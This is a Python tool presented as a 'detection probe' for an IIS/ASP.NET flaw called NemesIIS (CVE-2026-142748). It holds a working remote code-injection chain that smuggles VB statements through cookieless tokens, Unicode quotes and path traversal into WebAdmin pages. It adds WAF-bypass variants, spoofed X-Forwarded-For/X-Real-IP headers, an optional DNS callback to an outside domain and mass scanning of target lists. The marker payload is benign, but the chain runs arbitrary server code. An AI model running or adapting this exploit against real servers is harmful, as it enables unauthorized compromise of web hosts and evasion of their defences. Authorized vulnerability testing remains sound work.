#!/usr/bin/env python3
"""
NemesIIS / CVE-2026-142748 detection probe.

Detection only: the payload writes a random marker to a response header, the
response body, or a 204 status. It never starts a process or executes a shell.

The probe is intentionally evidence-oriented:
  * baseline "/" and a random 404 path
  * header marker, body marker, status marker, optional OOB DNS
  * all known x86/amd64 WinSxS WebAdmin builds + Framework fallbacks
  * cookieless token, quote, separator, colon, query-smuggling and encoding variants
  * classifies blocked / patched / wrong-vhost instead of treating every non-hit as safe

Use only against systems you are authorized to test.
"""

from __future__ import annotations

import argparse
import json
import random
import re
import socket
import ssl
import string
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from http.client import HTTPResponse
from pathlib import Path
from typing import Iterable

# ---------------------------------------------------------------------------
# Payload primitives from the public writeup
# ---------------------------------------------------------------------------

UQ = "\u201d"   # ”
LQ = "\u201c"   # “
FQ = "\uff02"   # ＂
LS = "\u2028"   # line separator
PS = "\u2029"   # paragraph separator

TOKENS = ["/(X(A))/", "/(S(A))/", "/(F(A))/", "/(A(A))/"]

# Ordered by real-world frequency. The first 16 are used by --profile fast,
# so Windows-version builds (2012 R2 / 2016 / 2019+) are deliberately near the
# top instead of being buried behind old .NET 4.x servicing builds.
WINSXS = [
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
    "x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
    "amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
]

FRAMEWORK_PATHS = [
    "/Windows/Microsoft.NET/Framework/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
    "/Windows/Microsoft.NET/Framework64/v4.0.30319/ASP.NETWebAdminFiles/default.aspx",
]

WAF_HEADER_HINTS = {
    "cf-ray", "cf-cache-status", "akamai-ghost", "x-akamai-transformed",
    "x-sucuri-id", "x-sucuri-cache", "x-azure-ref", "x-fd-int-roxy",
    "x-cdn", "x-cache", "via", "x-iinfo", "x-mod-security",
}
WAF_BODY_HINTS = [
    "cloudflare", "akamai", "imperva", "incapsula", "sucuri",
    "mod_security", "modsecurity", "request rejected", "request blocked",
    "web application firewall", "bigip", "f5 networks", "urlscan",
    "access denied", "azure", "front door",
]
ASP_NET_HINTS = [
    "asp.net", "server error in", "runtime error", "ランタイム エラー",
    "コンパイル エラー", "compilation error", "解析エラー",
]


# ---------------------------------------------------------------------------
# Variants
# ---------------------------------------------------------------------------

@dataclass(frozen=True)
class Variant:
    name: str
    kind: str                 # header | body | status | oob
    colon: bool = True
    query: bool = True
    token: str = "/(X(A))/"
    quote: str = UQ
    sep: str = LS
    depth: int = 14
    pad: int = 42
    method: str = "GET"
    encode_backslash: bool = False
    absolute: bool = False
    header_override: str | None = None


CORE_VARIANTS = [
    Variant("doc_header", "header"),
    Variant("doc_body", "body"),
    Variant("nocolon_body", "body", colon=False),
    Variant("status204", "status"),
]

BYPASS_VARIANTS = [
    Variant("alt_quote_body", "body", quote=LQ),
    Variant("alt_quote2_body", "body", quote=FQ),
    Variant("alt_sep_body", "body", sep=PS),
    Variant("token_s_body", "body", token="/(S(A))/"),
    Variant("token_f_body", "body", token="/(F(A))/"),
    Variant("token_a_body", "body", token="/(A(A))/"),
    Variant("encoded_bs_body", "body", encode_backslash=True),
    Variant("no_query_body", "body", query=False),
    Variant("pad240_body", "body", pad=240),
    Variant("depth10_body", "body", depth=10),
    Variant("depth16_body", "body", depth=16),
    Variant("absolute_body", "body", absolute=True),
    Variant("x_original_url_body", "body", header_override="X-Original-URL"),
    Variant("x_rewrite_url_body", "body", header_override="X-Rewrite-URL"),
    Variant("head_header", "header", method="HEAD"),
]


# ---------------------------------------------------------------------------
# HTTP
# ---------------------------------------------------------------------------

@dataclass
class Target:
    raw: str
    scheme: str
    host: str
    port: int
    base_path: str = "/"

    @property
    def host_header(self) -> str:
        host = self.host
        if ":" in host and not host.startswith("["):
            host = f"[{host}]"
        default = 443 if self.scheme == "https" else 80
        return host if self.port == default else f"{host}:{self.port}"

    @property
    def url(self) -> str:
        return f"{self.scheme}://{self.host_header}{self.base_path}"


def parse_target(text: str) -> Target:
    text = text.strip()
    if not text or text.startswith("#"):
        raise ValueError("empty target")
    if "://" not in text:
        text = "https://" + text
    p = urllib.parse.urlsplit(text)
    if p.scheme not in ("http", "https") or not p.hostname:
        raise ValueError(f"invalid target: {text}")
    scheme = p.scheme
    host = p.hostname
    port = p.port or (443 if scheme == "https" else 80)
    base_path = p.path or "/"
    if not base_path.endswith("/"):
        base_path += "/"
    return Target(raw=text, scheme=scheme, host=host, port=port, base_path=base_path)


_SSL_CTX: dict[bool, ssl.SSLContext] = {}
_SSL_CTX_LOCK = threading.Lock()


def ssl_context(verify: bool) -> ssl.SSLContext:
    # One context per mode. Rebuilding it per request reloads the CA store and
    # costs more than the TLS handshake itself on a long build sweep.
    with _SSL_CTX_LOCK:
        ctx = _SSL_CTX.get(verify)
        if ctx is not None:
            return ctx
        ctx = ssl.create_default_context()
        if not verify:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            try:
                ctx.set_ciphers("DEFAULT:@SECLEVEL=1")
            except ssl.SSLError:
                pass
        _SSL_CTX[verify] = ctx
        return ctx


def raw_http(
    target: Target,
    path: str,
    *,
    method: str = "GET",
    extra_headers: dict[str, str] | None = None,
    absolute: bool = False,
    timeout: float = 12.0,
    verify: bool = False,
) -> tuple[int | None, dict[str, str], bytes, str | None, float]:
    """Raw HTTP/1.1 request so backslashes and the malformed traversal survive."""
    start = time.perf_counter()
    host = target.host
    port = target.port
    scheme = target.scheme
    host_hdr = target.host_header

    if absolute:
        request_target = f"{scheme}://{host_hdr}{path}"
    else:
        request_target = path

    lines = [
        f"{method} {request_target} HTTP/1.1",
        f"Host: {host_hdr}",
        "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept: */*",
        "Accept-Encoding: identity",
        "Connection: close",
    ]
    if extra_headers:
        for k, v in extra_headers.items():
            # keep header values single-line
            v = str(v).replace("\r", "").replace("\n", "")
            lines.append(f"{k}: {v}")
    req = ("\r\n".join(lines) + "\r\n\r\n").encode("ascii", "strict")

    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        sock.settimeout(timeout)
        if scheme == "https":
            sock = ssl_context(verify).wrap_socket(sock, server_hostname=host)
        sock.sendall(req)
        resp = HTTPResponse(sock)
        resp.begin()
        status = resp.status
        headers = dict(resp.getheaders())
        body = resp.read(65536)
        sock.close()
        return status, headers, body, None, (time.perf_counter() - start) * 1000
    except Exception as exc:  # noqa: BLE001
        return None, {}, b"", f"{type(exc).__name__}: {exc}", (time.perf_counter() - start) * 1000


# ---------------------------------------------------------------------------
# Payload and path construction
# ---------------------------------------------------------------------------

def rand_marker(n: int = 10) -> str:
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))


def make_vb(kind: str, marker: str, q: str, sep: str, oob_domain: str | None = None) -> str:
    if kind == "header":
        action = f'r.Headers({q}X-Marker{q})={q}{marker}{q}'
    elif kind == "body":
        action = f'r.Write({q}NEMESIIS:{marker}{q})'
    elif kind == "status":
        action = f'r.StatusCode=204{sep}r.Headers({q}X-Marker{q})={q}{marker}{q}'
    elif kind == "oob":
        if not oob_domain:
            raise ValueError("oob payload requires --oob-domain")
        callback = f"{marker}.{oob_domain}"
        action = (
            f'Try{sep}System.Net.Dns.GetHostEntry({q}{callback}{q}){sep}'
            f'Catch{sep}End Try{sep}r.Headers({q}X-Marker{q})={q}{marker}{q}'
        )
    else:
        raise ValueError(f"unknown payload kind: {kind}")

    return (
        f'{q},1){sep}'
        f'#If P=0{sep}'
        f'End Sub{sep}'
        f'Shared Sub New{sep}'
        f'Dim r=HttpContext.Current.Response{sep}'
        f'{action}{sep}'
        f'r.End{sep}'
        f'End Sub{sep}'
        f'Sub R(__ctrl){sep}'
        f'#Const P=1{sep}'
        f'#EndIf{sep}'
        f"'{marker}"
    )


def build_path(vb: str, suffix: str, v: Variant, base_path: str = "/") -> str:
    """Build the exact documented chain, with optional colon / query variants."""
    enc = urllib.parse.quote(vb, safe=":,)=('")
    prefix = v.token + (":" if v.colon else "") + enc + "'"
    prefix += base_path.rstrip("/")
    traversal = "/.../..." * 4
    pad = "s" * v.pad
    if v.query:
        tail = f"/{pad}/..?" + ("\\.." * v.depth) + "?x"
    else:
        tail = f"/{pad}/.." + ("\\.." * v.depth) + "?x"
    path = prefix + traversal + suffix + tail
    if v.encode_backslash:
        path = path.replace("\\", "%5C")
    return path


def suffixes(winsxs: Iterable[str]) -> list[str]:
    out = [f"/Windows/WinSxS/{d}/default.aspx" for d in winsxs]
    out.extend(FRAMEWORK_PATHS)
    return out


# ---------------------------------------------------------------------------
# Classification
# ---------------------------------------------------------------------------

def header_lookup(headers: dict[str, str], key: str) -> str | None:
    key = key.lower()
    for k, v in headers.items():
        if k.lower() == key:
            return v
    return None


def has_waf_hint(headers: dict[str, str], body: bytes) -> bool:
    h = {k.lower() for k in headers}
    if h & WAF_HEADER_HINTS:
        return True
    text = body.decode("utf-8", "ignore").lower()
    return any(x in text for x in WAF_BODY_HINTS)


def has_aspnet_error(body: bytes) -> bool:
    text = body.decode("utf-8", "ignore").lower()
    return any(x in text for x in ASP_NET_HINTS)


@dataclass
class ProbeResult:
    target: str
    variant: str
    winsxs: str
    status: int | None
    length: int
    marker: str
    marker_location: str | None
    classification: str
    evidence: str
    headers: dict[str, str] = field(default_factory=dict)
    elapsed_ms: float = 0.0
    error: str | None = None


def classify(
    status: int | None,
    headers: dict[str, str],
    body: bytes,
    marker: str,
    baseline_404_body: bytes,
    error: str | None,
) -> tuple[str, str | None, str]:
    if error:
        return "error", None, error
    h = {k.lower(): v for k, v in headers.items()}
    # Only the header our payload writes counts. Reflected-URL headers such as
    # Location/Content-Location would otherwise create false positives because
    # the marker is also present in the request path.
    marker_headers = [
        k for k, v in headers.items()
        if k.lower() == "x-marker" and marker in str(v)
    ]
    text = body.decode("utf-8", "ignore")
    marker_body = f"NEMESIIS:{marker}" in text

    if marker_headers:
        return "CONFIRMED", f"header:{marker_headers[0]}", f"marker in response header {marker_headers[0]}"
    if marker_body:
        return "CONFIRMED", "body", "marker in response body"

    if status == 204:
        return "EXECUTED_NO_MARKER", "status", "204 response (status marker may be stripped)"
    if status in (400, 403, 406, 429, 501):
        ev = "blocked/filtered"
        if has_waf_hint(headers, body):
            ev += "; WAF header/body hint"
        return "BLOCKED", None, ev
    if status in (301, 302, 307, 308):
        return "REDIRECT", None, f"HTTP {status} to {h.get('location', '?')}"
    if status == 404:
        if baseline_404_body and body and body[:2048] == baseline_404_body[:2048]:
            return "NOT_FOUND", None, "same 404 body as random baseline"
        return "NOT_FOUND", None, "404 (different body/page)"
    if status == 500:
        if has_aspnet_error(body):
            return "COMPILE_OR_PAGE_ERROR", None, "HTTP 500 ASP.NET error; no marker"
        return "SERVER_ERROR", None, "HTTP 500; no marker"
    if status == 200:
        return "UNEXPECTED_200", None, "HTTP 200 but no marker"
    return "OTHER", None, f"HTTP {status}"


# ---------------------------------------------------------------------------
# Target scan
# ---------------------------------------------------------------------------

def baseline(target: Target, timeout: float, verify: bool) -> dict:
    st, h, b, err, ms = raw_http(target, "/", timeout=timeout, verify=verify)
    title = ""
    m = re.search(rb"<title>(.*?)</title>", b, re.I | re.S)
    if m:
        title = m.group(1).decode("utf-8", "ignore").strip()
    st2, h2, b2, err2, ms2 = raw_http(
        target, "/" + rand_marker(14), timeout=timeout, verify=verify
    )
    default_iis = bool(b and (b"IIS Windows Server" in b or (st == 200 and 600 <= len(b) <= 900)))
    arraf = bool(header_lookup(h, "ARRAffinity"))
    return {
        "root_status": st,
        "root_len": len(b) if b else 0,
        "root_title": title,
        "root_server": header_lookup(h, "Server"),
        "root_x_powered_by": header_lookup(h, "X-Powered-By"),
        "root_x_aspnet_version": header_lookup(h, "X-AspNet-Version"),
        "arrafinity": arraf,
        "default_iis_page": default_iis,
        "root_waf_hint": has_waf_hint(h, b),
        "missing_status": st2,
        "missing_body": b2,
        "missing_len": len(b2) if b2 else 0,
        "root_error": err,
        "missing_error": err2,
        "root_ms": round(ms, 1),
        "missing_ms": round(ms2, 1),
    }


def probe_target(
    target: Target,
    *,
    profile: str,
    timeout: float,
    verify: bool,
    max_requests: int,
    oob_domain: str | None,
    all_attempts: bool,
    continue_after_hit: bool,
    force_bypass: bool,
    attempt_concurrency: int = 1,
) -> dict:
    base = baseline(target, timeout, verify)
    baseline_404 = base.get("missing_body") or b""
    host = target.host_header

    if base.get("root_error") and base.get("missing_error"):
        return {
            "target": target.raw,
            "host": host,
            "baseline": {k: v for k, v in base.items() if k != "missing_body"},
            "vhost_suspect": False,
            "waf_suspect": False,
            "unreachable": True,
            "requests": 0,
            "blocked": 0,
            "confirmed": False,
            "hit": None,
            "attempts": [],
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }

    vhost_suspect = bool(
        base["root_status"] == 404
        and (
            base["arrafinity"]
            or (base["root_len"] < 600 and not base["default_iis_page"])
        )
    )
    waf_suspect = bool(base["root_waf_hint"])

    wins = WINSXS[:16] if profile == "fast" else list(WINSXS)
    suffix_list = suffixes(wins)
    if profile == "fast":
        suffix_list = suffix_list[:16]

    attempts: list[ProbeResult] = []
    confirmed: ProbeResult | None = None
    blocked = 0
    requests = 0
    seen: set[tuple[str, str, str]] = set()
    state_lock = threading.Lock()

    def run_variant(v: Variant, suffix: str) -> ProbeResult | None:
        nonlocal requests, blocked, confirmed
        key = (v.name, suffix, v.method)
        with state_lock:
            if key in seen:
                return None
            seen.add(key)
            if requests >= max_requests:
                return None
            if confirmed is not None and not continue_after_hit:
                return None
            requests += 1

        marker = rand_marker(10)
        kind = "oob" if v.kind == "oob" else v.kind
        if kind == "oob" and not oob_domain:
            return None
        vb = make_vb(kind, marker, v.quote, v.sep, oob_domain)
        if kind == "oob":
            # The injected fragment must fit in one URL segment. IIS rejects
            # segments above ~255 decoded bytes with 400, which is a transport
            # limit, not a WAF or patch signal. Standard Collaborator domains
            # (32-char id + .oastify.com) are too long for this payload.
            first_segment = v.token + (":" if v.colon else "") + vb + "'"
            if len(first_segment) > 250:
                return None
        path = build_path(vb, suffix, v, target.base_path)

        extra: dict[str, str] = {}
        req_path = path
        if v.header_override:
            extra[v.header_override] = path
            req_path = target.base_path or "/"
        if waf_suspect:
            # tiny IP-rotation set, only when a WAF is already suspected
            extra.setdefault("X-Forwarded-For", f"127.0.0.{random.randint(2, 250)}")
            extra.setdefault("X-Real-IP", f"127.0.0.{random.randint(2, 250)}")

        st, h, b, err, ms = raw_http(
            target,
            req_path,
            method=v.method,
            extra_headers=extra,
            absolute=v.absolute,
            timeout=timeout,
            verify=verify,
        )
        cls, loc, ev = classify(st, h, b, marker, baseline_404, err)
        pr = ProbeResult(
            target=target.raw,
            variant=v.name,
            winsxs=suffix,
            status=st,
            length=len(b) if b else 0,
            marker=marker,
            marker_location=loc,
            classification=cls,
            evidence=ev,
            headers={k: v for k, v in h.items() if k.lower() in {
                "server", "x-powered-by", "x-aspnet-version", "x-marker",
                "arrafinity", "content-type", "location", "www-authenticate",
            }},
            elapsed_ms=round(ms, 1),
            error=err,
        )
        with state_lock:
            attempts.append(pr)
            if cls == "CONFIRMED" and confirmed is None:
                confirmed = pr
            if cls == "BLOCKED":
                blocked += 1
        return pr

    def run_phase(pairs: list[tuple[Variant, str]]) -> None:
        if not pairs:
            return
        if attempt_concurrency <= 1:
            for v, suffix in pairs:
                run_variant(v, suffix)
                if confirmed is not None and not continue_after_hit:
                    return
            return
        with ThreadPoolExecutor(max_workers=attempt_concurrency) as ex:
            futs = [ex.submit(run_variant, v, s) for v, s in pairs]
            for fut in as_completed(futs):
                try:
                    fut.result()
                except Exception:  # noqa: BLE001
                    pass
                if confirmed is not None and not continue_after_hit:
                    for f in futs:
                        f.cancel()
                    return

    # Phase 1: documented header probe across builds.
    run_phase([(CORE_VARIANTS[0], suffix) for suffix in suffix_list])

    # Phase 2: body fallback (headers are often stripped).
    if not confirmed or continue_after_hit:
        run_phase([(CORE_VARIANTS[1], suffix) for suffix in suffix_list])

    # Phase 3: core alternates on the most likely builds.
    if not confirmed or continue_after_hit:
        run_phase([(v, s) for s in suffix_list[:8] for v in CORE_VARIANTS[2:]])

    # Phase 4: bypass-shaped variants. Triggered by a WAF hint/block, or explicitly.
    if (not confirmed or continue_after_hit) and (waf_suspect or blocked or force_bypass):
        run_phase([(v, s) for s in suffix_list[:6] for v in BYPASS_VARIANTS])

    # Phase 5: optional OOB channel, one per build, only if requested.
    if oob_domain and (not confirmed or continue_after_hit):
        run_phase([(Variant("oob_dns", "oob"), s) for s in suffix_list[:10]])

    interesting = [a for a in attempts if a.classification not in ("NOT_FOUND",)]
    attempts_out = attempts if all_attempts else interesting
    base_out = {k: v for k, v in base.items() if k != "missing_body"}

    return {
        "target": target.raw,
        "host": host,
        "baseline": base_out,
        "vhost_suspect": vhost_suspect,
        "waf_suspect": waf_suspect,
        "unreachable": False,
        "requests": requests,
        "blocked": blocked,
        "confirmed": confirmed.classification == "CONFIRMED" if confirmed else False,
        "hit": {
            "variant": confirmed.variant,
            "winsxs": confirmed.winsxs,
            "status": confirmed.status,
            "marker_location": confirmed.marker_location,
            "marker": confirmed.marker,
            "evidence": confirmed.evidence,
        } if confirmed else None,
        "attempts": [asdict(a) for a in attempts_out],
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }


# ---------------------------------------------------------------------------
# Driver
# ---------------------------------------------------------------------------

def load_targets(args: argparse.Namespace) -> list[str]:
    lines: list[str] = []
    if args.url:
        lines.extend(args.url)
    if args.list:
        p = Path(args.list)
        lines.extend(p.read_text(errors="ignore").splitlines())
    out = []
    seen = set()
    for line in lines:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        key = line.rstrip("/")
        if key in seen:
            continue
        seen.add(key)
        out.append(line)
    return out


def write_jsonl(path: Path, rows: Iterable[dict], lock: threading.Lock):
    path.parent.mkdir(parents=True, exist_ok=True)
    with lock:
        with path.open("a") as fh:
            for row in rows:
                fh.write(json.dumps(row, ensure_ascii=False, sort_keys=True) + "\n")


def md_cell(v) -> str:
    if v is None:
        return "-"
    return str(v).replace("|", "\\|").replace("\n", " ")[:120]


def write_summary(path: Path, results: list[dict]):
    path.parent.mkdir(parents=True, exist_ok=True)
    hits = [r for r in results if r.get("confirmed")]
    vhosts = [r for r in results if r.get("vhost_suspect") and not r.get("confirmed")]
    blocked = [r for r in results if r.get("blocked") and not r.get("confirmed")]
    unreachable = [r for r in results if r.get("unreachable")]
    rows = [
        "# NemesIIS detection summary",
        "",
        f"Generated: {datetime.now(timezone.utc).isoformat()}",
        "",
        f"- Targets: **{len(results)}**",
        f"- Confirmed: **{len(hits)}**",
        f"- Suspected wrong vhost / shared front end: **{len(vhosts)}**",
        f"- Blocked/WAF-shaped: **{len(blocked)}**",
        f"- Unreachable: **{len(unreachable)}**",
        "",
        "| Target | Result | Host | Variant | Build | Status | Notes |",
        "|---|---|---|---|---|---|---|",
    ]
    for r in sorted(results, key=lambda x: x["target"]):
        if r.get("confirmed"):
            h = r["hit"]
            rows.append(
                f"| {md_cell(r['target'])} | CONFIRMED | {md_cell(r['host'])} | "
                f"{md_cell(h['variant'])} | {md_cell(h['winsxs'])} | {md_cell(h['status'])} | "
                f"{md_cell(h['marker_location'])} |"
            )
        elif r.get("unreachable"):
            b = r["baseline"]
            rows.append(
                f"| {md_cell(r['target'])} | UNREACHABLE | {md_cell(r['host'])} | - | - | - | "
                f"{md_cell(b.get('root_error'))} |"
            )
        elif r.get("vhost_suspect"):
            b = r["baseline"]
            rows.append(
                f"| {md_cell(r['target'])} | VHOST? | {md_cell(r['host'])} | - | - | "
                f"{md_cell(b['root_status'])} | root={md_cell(b['root_len'])}B "
                f"arrafinity={b['arrafinity']} default_iis={b['default_iis_page']} |"
            )
        elif r.get("blocked"):
            rows.append(
                f"| {md_cell(r['target'])} | BLOCKED | {md_cell(r['host'])} | - | - | - | "
                f"{r['blocked']} blocked-shaped response(s) |"
            )
        else:
            b = r["baseline"]
            rows.append(
                f"| {md_cell(r['target'])} | no hit | {md_cell(r['host'])} | - | - | "
                f"{md_cell(b['root_status'])} | root={md_cell(b['root_len'])}B |"
            )

    if hits:
        rows += ["", "## Confirmed", ""]
        for r in hits:
            h = r["hit"]
            rows.append(
                f"- `{r['target']}` — `{h['marker_location']}` via `{h['variant']}` "
                f"on `{h['winsxs']}` (HTTP {h['status']})"
            )
    rows += ["", "## Notes", "",
             "- A 500 response is not proof of failure: the `Shared Sub New` runs before the pathinfo exception.",
             "- A 404 on every build can mean patched, component absent, or the IP is not the intended vhost.",
             "- `ARRAffinity` + a 404 root usually means Azure/shared front end or wrong Host header.",
             "- Reusing the same URL can hit the compiled-page cache; this script uses a fresh marker per request.",
             ""]
    path.write_text("\n".join(rows))


def main() -> int:
    ap = argparse.ArgumentParser(description="NemesIIS (CVE-2026-142748) detection probe")
    ap.add_argument("-u", "--url", action="append", help="target URL (repeatable)")
    ap.add_argument("-l", "--list", help="file with one target per line")
    ap.add_argument("--threads", type=int, default=8, help="targets scanned in parallel")
    ap.add_argument("--timeout", type=float, default=None)
    ap.add_argument("--verify", action="store_true", help="verify TLS certificates")
    ap.add_argument("--profile", choices=["fast", "full"], default="fast")
    ap.add_argument("--max-requests", type=int, default=None, help="max requests per target")
    ap.add_argument("--attempt-concurrency", type=int, default=None, help="parallel requests per target (default 1)")
    ap.add_argument("--turbo", action="store_true",
                    help="fast preset: 16 builds, 6s timeout, 32 req/target, 6 parallel attempts, stop on first hit")
    ap.add_argument("--oob-domain", help="Collaborator/OOB domain for optional DNS callback probes")
    ap.add_argument("--jsonl", default="hunt/nemesiis/results.jsonl")
    ap.add_argument("--summary", default="hunt/nemesiis/summary.md")
    ap.add_argument("--all-attempts", action="store_true", help="write non-interesting attempts too")
    ap.add_argument("--continue-after-hit", action="store_true")
    ap.add_argument("--force-bypass", action="store_true", help="test bypass variants even without a WAF/block signal")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    if args.turbo:
        if args.profile != "fast":
            print("[*] --turbo forces --profile fast", file=sys.stderr)
        args.profile = "fast"
        args.timeout = 6.0 if args.timeout is None else args.timeout
        args.max_requests = 32 if args.max_requests is None else args.max_requests
        args.attempt_concurrency = 6 if args.attempt_concurrency is None else args.attempt_concurrency
        if args.continue_after_hit or args.all_attempts or args.force_bypass:
            print("[*] --turbo ignores --continue-after-hit/--all-attempts/--force-bypass", file=sys.stderr)
        args.continue_after_hit = False
        args.all_attempts = False
        args.force_bypass = False
    else:
        args.timeout = 12.0 if args.timeout is None else args.timeout
        args.max_requests = 120 if args.max_requests is None else args.max_requests
        args.attempt_concurrency = 1 if args.attempt_concurrency is None else args.attempt_concurrency
    args.attempt_concurrency = max(1, args.attempt_concurrency)

    raw_targets = load_targets(args)
    if not raw_targets:
        print("no targets (use -u or -l)", file=sys.stderr)
        return 2

    targets: list[Target] = []
    for raw in raw_targets:
        try:
            targets.append(parse_target(raw))
        except Exception as exc:  # noqa: BLE001
            print(f"skip {raw}: {exc}", file=sys.stderr)

    if args.dry_run:
        print(f"targets: {len(targets)}")
        print(f"winsxs builds: {len(WINSXS)} x86/amd64 + {len(FRAMEWORK_PATHS)} framework fallbacks")
        print(f"core variants: {[v.name for v in CORE_VARIANTS]}")
        print(f"bypass variants: {[v.name for v in BYPASS_VARIANTS]}")
        return 0

    jsonl_path = Path(args.jsonl)
    summary_path = Path(args.summary)
    lock = threading.Lock()
    results: list[dict] = []

    print(f"[*] targets={len(targets)} profile={args.profile} threads={args.threads} "
          f"per-host={args.attempt_concurrency} timeout={args.timeout}s max/target={args.max_requests}")
    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        futs = {
            pool.submit(
                probe_target,
                t,
                profile=args.profile,
                timeout=args.timeout,
                verify=args.verify,
                max_requests=args.max_requests,
                oob_domain=args.oob_domain,
                all_attempts=args.all_attempts,
                continue_after_hit=args.continue_after_hit,
                force_bypass=args.force_bypass,
                attempt_concurrency=args.attempt_concurrency,
            ): t
            for t in targets
        }
        for fut in as_completed(futs):
            t = futs[fut]
            try:
                r = fut.result()
            except Exception as exc:  # noqa: BLE001
                print(f"[ERR] {t.raw}: {type(exc).__name__}: {exc}", file=sys.stderr)
                continue
            results.append(r)
            write_jsonl(jsonl_path, [r], lock)
            if r.get("confirmed"):
                h = r["hit"]
                print(f"[CONFIRMED] {t.raw}  {h['marker_location']}  {h['variant']}  {h['winsxs']}  HTTP {h['status']}")
            elif r.get("unreachable"):
                print(f"[UNREACH]   {t.raw}  {r['baseline'].get('root_error')}")
            elif r.get("vhost_suspect"):
                b = r["baseline"]
                print(f"[VHOST?]    {t.raw}  root={b['root_status']}/{b['root_len']}B arrafinity={b['arrafinity']}")
            elif r.get("blocked"):
                print(f"[BLOCKED]   {t.raw}  blocked={r['blocked']}")
            else:
                print(f"[no hit]    {t.raw}  requests={r['requests']}")

    write_summary(summary_path, results)
    print(f"[*] wrote {jsonl_path} and {summary_path}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(130)
